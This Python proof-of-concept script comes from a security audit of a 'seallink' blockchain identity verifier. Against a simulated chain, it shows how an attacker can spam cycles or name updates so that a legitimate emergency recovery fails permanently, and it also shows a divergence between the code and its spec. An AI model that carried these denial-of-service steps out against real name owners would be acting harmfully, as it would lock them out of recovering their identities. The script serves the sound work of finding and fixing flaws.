#!/usr/bin/env python3
"""PoC for F-18 (H3-01): MAX_AUTOMATON_STEPS=1024 Permanent 0x0c Recovery Brick
& 16,385-Update History Bound Divergence.

Covers:
  1. Class I HIGH (seallink_verifier.py:7608-7611; SPEC-04:257):
     An attacker controlling compromised B_1 and a single T_offer transaction on
     attacker-controlled B_2 (520 consent outputs) posts 512 0x13+0x10 cycles on
     B_1 (1,026 updates << 16,384). Each cycle consumes 2 state-changing steps
     (1,024 steps total), so any subsequent lawful 0x0c emergency recovery hits
     step 1,025 > MAX_AUTOMATON_STEPS (1024) and permanently fails closed with
     ORIGIN_STATUS_INCOMPLETE. Negative control: 511 cycles (1,024 total steps
     including 0x0c open + promote) admits id/b3 cleanly.
  2. Class I HIGH + Class II MEDIUM (seallink_verifier.py:3206, 6375-6490, 7249;
     SPEC-04:214, 257):
     16,385 updates on B_1 brick resolve_name (NAME_HISTORY_UNAVAILABLE) vs the
     16,384-update negative control (ADMIT), and truncated 0x0c recovery refuses
     ORIGIN_STATUS_INCOMPLETE. With history_truncated=False and 16,385 updates,
     Python verify_origin_and_status omits the 16,384 prefix bound and ADMITS
     id/b3, diverging from SPEC-04:257's consensus max_name_history_entries cap.
"""

import copy
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
DER_SIG_ALL = sv.make_segwit_input("0" * 64, 0, sighash=0x01)["witness"][0]


def h32(label: str) -> str:
    return sl.sha256(f"poc18:{label}".encode()).hex()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict:
    sk = sl.deterministic_privkey(f"poc18:{label}")
    pk33 = sl.compressed_pubkey(sk)
    pol = {"kind": "key", "pk": pk33}
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "spk": sl.compile_script_policy(pol)[0].hex(),
        "pol": pol,
    }


def make_chain(tip_h: int = 752000, now: int = 1770000000, span: int = 5000) -> dict:
    blks = {bh(h): h for h in range(tip_h - span, tip_h + 1)}
    bts = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - span, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": bts,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - span + 10),
                "block_time": bts[str(tip_h - span + 10)],
                "confirmed_height": tip_h - span + 10,
                "outputs": {"0": {"script_pubkey_hex": fk["spk"], "value_sat": 1000000}},
            }
        },
        "_ftx": ftx,
        "_fk": fk,
    }


def w_input(ch: dict, ptx: str | None = None, pv: int = 0, ki: dict | None = None) -> dict:
    ptx = ptx or ch["_ftx"]
    ki = ki or ch["_fk"]
    return sv.make_segwit_input(
        ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["spk"]
    )


def add_tx(
    ch: dict,
    txid: str,
    height: int,
    outs: dict,
    inputs: list | None = None,
    opret: str | None = None,
    ver: int | None = None,
) -> None:
    o = copy.deepcopy(outs)
    if opret is not None and "0" not in o:
        o["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
    tx = {
        "block_hash": bh(height),
        "block_time": ch["block_times"][str(height)],
        "confirmed_height": height,
        "inputs": inputs if inputs is not None else [w_input(ch)],
        "outputs": o,
    }
    if ver is not None:
        tx["version"] = ver
    ch["txs"][txid] = tx


def add_name(
    ch: dict,
    name: str,
    reg: dict,
    pol: dict,
    val: dict,
    fh: int = 748000,
    uh: int = 748100,
    extras: list | None = None,
) -> dict:
    rec = sv.make_name_history(
        name,
        reg,
        pol,
        val,
        first_height=fh,
        update_height=uh,
        extra_updates=extras,
        firstupdate_self_funded=True,
    )
    for u in rec["updates"]:
        u["block_hash"] = bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"][name] = rec
    return rec


def to_cv(ch: dict) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    ch = make_chain(tip_h=752000, span=5000)
    ki_o, ki_c = kp("iss-o"), kp("iss-c")
    kb1, kb2, kb3 = kp("b1"), kp("b2"), kp("b3")
    kbs, kss, kd, ka = kp("bs"), kp("ss"), kp("disp"), kp("arb")

    rec_pol = {
        "kind": "branch",
        "template": "both_of_2",
        "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"]),
    }
    rec_spk, rec_ws = sl.compile_script_policy(rec_pol)

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_rpin = {
        "name": "id/reg",
        "owner_policy": ki_o["pol"],
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [ki_c["xonly"]]},
    }
    add_name(ch, "id/reg", iss_reg, ki_o["pol"], {"link": {"cred": ki_c["xonly"]}}, fh=747100, uh=747200)

    bs_tx, ss_tx, rs_tx = h32("bs"), h32("ss"), h32("rs")
    add_tx(ch, bs_tx, 747300, {"0": {"script_pubkey_hex": kbs["spk"], "value_sat": 1000}})
    add_tx(ch, ss_tx, 747300, {"0": {"script_pubkey_hex": kss["spk"], "value_sat": 1000}})
    add_tx(ch, rs_tx, 747300, {"0": {"script_pubkey_hex": rec_spk.hex(), "value_sat": 1000}})

    orig_p = {
        "binding_seal": {"script_policy": kbs["pol"], "txid": bs_tx, "vout": 0},
        "claims": {"intended_name": "id/b1", "intended_owner_policy": kb1["pol"]},
        "genesis": GENESIS,
        "issuer": iss_rpin,
        "name_recovery": {
            "mode": "dual_party_delayed",
            "disposer_pk": kd["pk33"],
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "recovery_seal": {"script_policy": rec_pol, "txid": rs_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "agent",
        "request_sha256": h32("req"),
        "status_seal": {"script_policy": kss["pol"], "txid": ss_tx, "vout": 0},
        "subject_initial_key": kb1["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_c["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = h32("orig-atx")
    add_tx(ch, orig_atx, 747400, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    b1_reg = {"txid": h32("b1-fu"), "vout": 0}
    b1_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/b1",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kb1["pol"],
        "registration": b1_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1_obj)
    bind_tx = h32("bind-tx")
    ch["txs"][bs_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    add_tx(
        ch,
        bind_tx,
        747600,
        {},
        inputs=[w_input(ch, bs_tx, 0, kbs)],
        opret=sl.encode_opreturn(0x0c, b1_id, reg_txid_hex=b1_reg["txid"], reg_vout=0).hex(),
    )

    # Attacker-controlled B_2 with ONE T_offer transaction fanning out 520 consent UTXOs
    b2_reg = {"txid": h32("b2-fu"), "vout": 0}
    offer_tx = h32("b2-offer")
    b2_rec = add_name(
        ch,
        "id/b2",
        b2_reg,
        kb2["pol"],
        {},
        fh=747700,
        uh=747800,
        extras=[{"txid": offer_tx, "confirmed_height": 747900, "value": {}}],
    )
    offer_outs = {str(i + 1): {"script_pubkey_hex": kb2["spk"], "value_sat": 1000} for i in range(520)}
    add_tx(ch, offer_tx, 747900, offer_outs, inputs=[w_input(ch, b2_rec["updates"][1]["txid"], 0, kb2)], ver=0x7100)

    # Lawful 0x0c emergency recovery B_1 -> B_3 at h_rec = 751000 (matures at 751144)
    b3_reg = {"txid": h32("b3-fu"), "vout": 0}
    add_name(ch, "id/b3", b3_reg, kb3["pol"], {"link": {"origin": oid}}, fh=750900, uh=750950)
    b3_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/b3",
        "network": "main",
        "next_recovery_policy": rec_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": kb3["pol"],
        "registration": b3_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b3_id = sl.object_id(b3_obj)
    rec_tx = h32("rec-tx")
    rec_in = {
        "prev_txid": rs_tx,
        "prev_vout": 0,
        "script_sig_hex": "",
        "witness": ["", DER_SIG_ALL, DER_SIG_ALL, rec_ws.hex()],
        "prevout_script_pubkey_hex": rec_spk.hex(),
    }
    ch["txs"][rs_tx]["outputs"]["0"]["spent_by_txid"] = rec_tx
    add_tx(
        ch,
        rec_tx,
        751000,
        {"1": {"script_pubkey_hex": rec_spk.hex(), "value_sat": 1000}},
        inputs=[rec_in],
        opret=sl.encode_opreturn(0x0c, b3_id, reg_txid_hex=b3_reg["txid"], reg_vout=0).hex(),
    )

    ob = {
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "name_binding_txid": bind_tx,
        "name_binding": b1_obj,
        "recovery_bindings": [b3_obj],
    }

    # ------------------------------------------------------------------
    # Part 1: MAX_AUTOMATON_STEPS = 1024 permanent 0x0c recovery brick
    # ------------------------------------------------------------------
    def run_rebind_cancel_cycles(n_cycles: int) -> tuple[dict | None, str | None, int]:
        c = copy.deepcopy(ch)
        extras = []
        for i in range(n_cycles):
            h13 = 748000 + 2 * i
            h10 = h13 + 1
            cid = h32(f"cand-{i}")
            t13 = h32(f"tx13-{i}")
            t10 = h32(f"tx10-{i}")
            f13 = sl.encode_opreturn(0x13, cid, b2_reg_txid_hex=b2_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()
            f10 = sl.encode_opreturn(0x10, cid).hex()
            extras.append({"txid": t13, "confirmed_height": h13, "value": {}, "opreturn_hex": f13})
            extras.append({"txid": t10, "confirmed_height": h10, "value": {}, "opreturn_hex": f10})
        b1_rec = add_name(c, "id/b1", b1_reg, kb1["pol"], {"link": {"origin": oid}}, fh=747500, uh=747700, extras=extras)
        for i in range(n_cycles):
            u_idx = 2 + 2 * i
            t13 = b1_rec["updates"][u_idx]["txid"]
            h13 = b1_rec["updates"][u_idx]["confirmed_height"]
            p_tid = b1_rec["updates"][u_idx - 1]["txid"]
            cid = h32(f"cand-{i}")
            f13 = sl.encode_opreturn(0x13, cid, b2_reg_txid_hex=b2_reg["txid"], b2_reg_vout=0, delay_blocks=144).hex()
            add_tx(c, t13, h13, {}, inputs=[w_input(c, p_tid, 0, kb1), w_input(c, offer_tx, i + 1, kb2)], opret=f13, ver=0x7100)
        verifier = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin])
        assert verifier.max_automaton_steps == 1024
        st, err = verifier.verify_origin_and_status(ob, to_cv(c))
        return st, err, len(b1_rec["updates"])

    # Negative control: 511 cycles => 1022 cycle steps + 2 0x0c steps = 1024 <= 1024 -> ADMIT id/b3
    st_511, err_511, n_upds_511 = run_rebind_cancel_cycles(511)
    print(f"Part1 NEG_CTRL (511 cycles, {n_upds_511} B1 updates, 1024 steps): err={err_511}, binding={st_511['binding']['name'] if st_511 else None}")
    assert err_511 is None and st_511 is not None and st_511["binding"]["name"] == "id/b3"

    # Exploit: 512 cycles => 1024 cycle steps + 0x0c open = step 1025 > 1024 -> permanent ORIGIN_STATUS_INCOMPLETE
    st_512, err_512, n_upds_512 = run_rebind_cancel_cycles(512)
    print(f"Part1 EXPLOIT  (512 cycles, {n_upds_512} B1 updates, 1025 steps): err={err_512}, state={st_512}")
    assert n_upds_512 == 1026 and n_upds_512 < 16384
    assert st_512 is None and err_512 == "ORIGIN_STATUS_INCOMPLETE"

    # ------------------------------------------------------------------
    # Part 2: 16,385-update history bound brick & SPEC-04:257 divergence
    # ------------------------------------------------------------------
    def make_spam_chain(total_updates: int) -> dict:
        ch_sp = make_chain(tip_h=752000, span=5000)
        ch_sp["txs"] = copy.deepcopy(ch["txs"])
        ch_sp["names"]["id/reg"] = copy.deepcopy(ch["names"]["id/reg"])
        ch_sp["names"]["id/b3"] = copy.deepcopy(ch["names"]["id/b3"])
        b1_base = add_name(ch_sp, "id/b1", b1_reg, kb1["pol"], {"link": {"origin": oid}}, fh=747500, uh=747700)
        upds = [b1_base["updates"][0]]
        prev_t = b1_base["updates"][0]["txid"]
        out_hex_empty = sl.encode_name_output("NAME_UPDATE", bytes.fromhex(kb1["spk"]), name=b"id/b1", value=b"{}").hex()
        for j in range(total_updates - 1):
            tid_j = f"{j + 1:064x}"
            h_j = 747700 + (j // 100)
            upds.append(
                {
                    "confirmed_height": h_j,
                    "block_hash": bh(h_j),
                    "block_time": ch_sp["block_times"][str(h_j)],
                    "op": "NAME_UPDATE",
                    "output_script_hex": out_hex_empty,
                    "owner_policy": kb1["pol"],
                    "prev_input": {
                        "sighash_bytes": [1],
                        "txid": prev_t,
                        "vout": 0,
                        "witness_policy": kb1["pol"],
                    },
                    "txid": tid_j,
                    "vout": 0,
                }
            )
            prev_t = tid_j
        ch_sp["names"]["id/b1"]["updates"] = upds
        assert len(upds) == total_updates
        return ch_sp

    verifier = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin])
    assert verifier.max_history_steps == 16384

    # Negative control: 16,384 updates -> resolve_name succeeds
    ch_16384 = make_spam_chain(16384)
    res_16384, err_res_16384 = verifier.resolve_name("id/b1", to_cv(ch_16384), expected_registration=b1_reg)
    print(f"Part2 NEG_CTRL (16,384 updates resolve_name): err={err_res_16384}, keys={sorted(res_16384.keys()) if res_16384 else None}")
    assert err_res_16384 is None and res_16384 is not None

    # Exploit 2a: 16,385 updates -> resolve_name bricks with NAME_HISTORY_UNAVAILABLE (bricks capacity/1 handover)
    ch_16385 = make_spam_chain(16385)
    res_16385, err_res_16385 = verifier.resolve_name("id/b1", to_cv(ch_16385), expected_registration=b1_reg)
    print(f"Part2 EXPLOIT_2a (16,385 updates resolve_name): err={err_res_16385}")
    assert res_16385 is None and err_res_16385 == "NAME_HISTORY_UNAVAILABLE"

    # Exploit 2b (Class II divergence vs SPEC-04:257):
    # With 16,385 updates and history_truncated=False, Python verify_origin_and_status omits the 16384 cap and ADMITS id/b3
    st_16k_nt, err_16k_nt = verifier.verify_origin_and_status(ob, to_cv(ch_16385))
    print(
        f"Part2 DIVERGENCE_2b (16,385 updates, history_truncated=False -> Python ADMITS vs SPEC-04:257 cap): "
        f"err={err_16k_nt}, binding={st_16k_nt['binding']['name'] if st_16k_nt else None}"
    )
    assert err_16k_nt is None and st_16k_nt is not None and st_16k_nt["binding"]["name"] == "id/b3"

    # Exploit 2c (Class I): With history_truncated=True (as emitted by a spec-compliant capped indexer), 0x0c recovery bricks
    ch_16385["names"]["id/b1"]["history_truncated"] = True
    ch_16385["names"]["id/b1"]["first_error_height"] = 747864
    st_16k_tr, err_16k_tr = verifier.verify_origin_and_status(ob, to_cv(ch_16385))
    print(f"Part2 EXPLOIT_2c (16,385 updates, history_truncated=True -> 0x0c bricked): err={err_16k_tr}")
    assert st_16k_tr is None and err_16k_tr == "ORIGIN_STATUS_INCOMPLETE"

    print("PASS: poc_18_automaton_1024_recovery_brick")


if __name__ == "__main__":
    main()
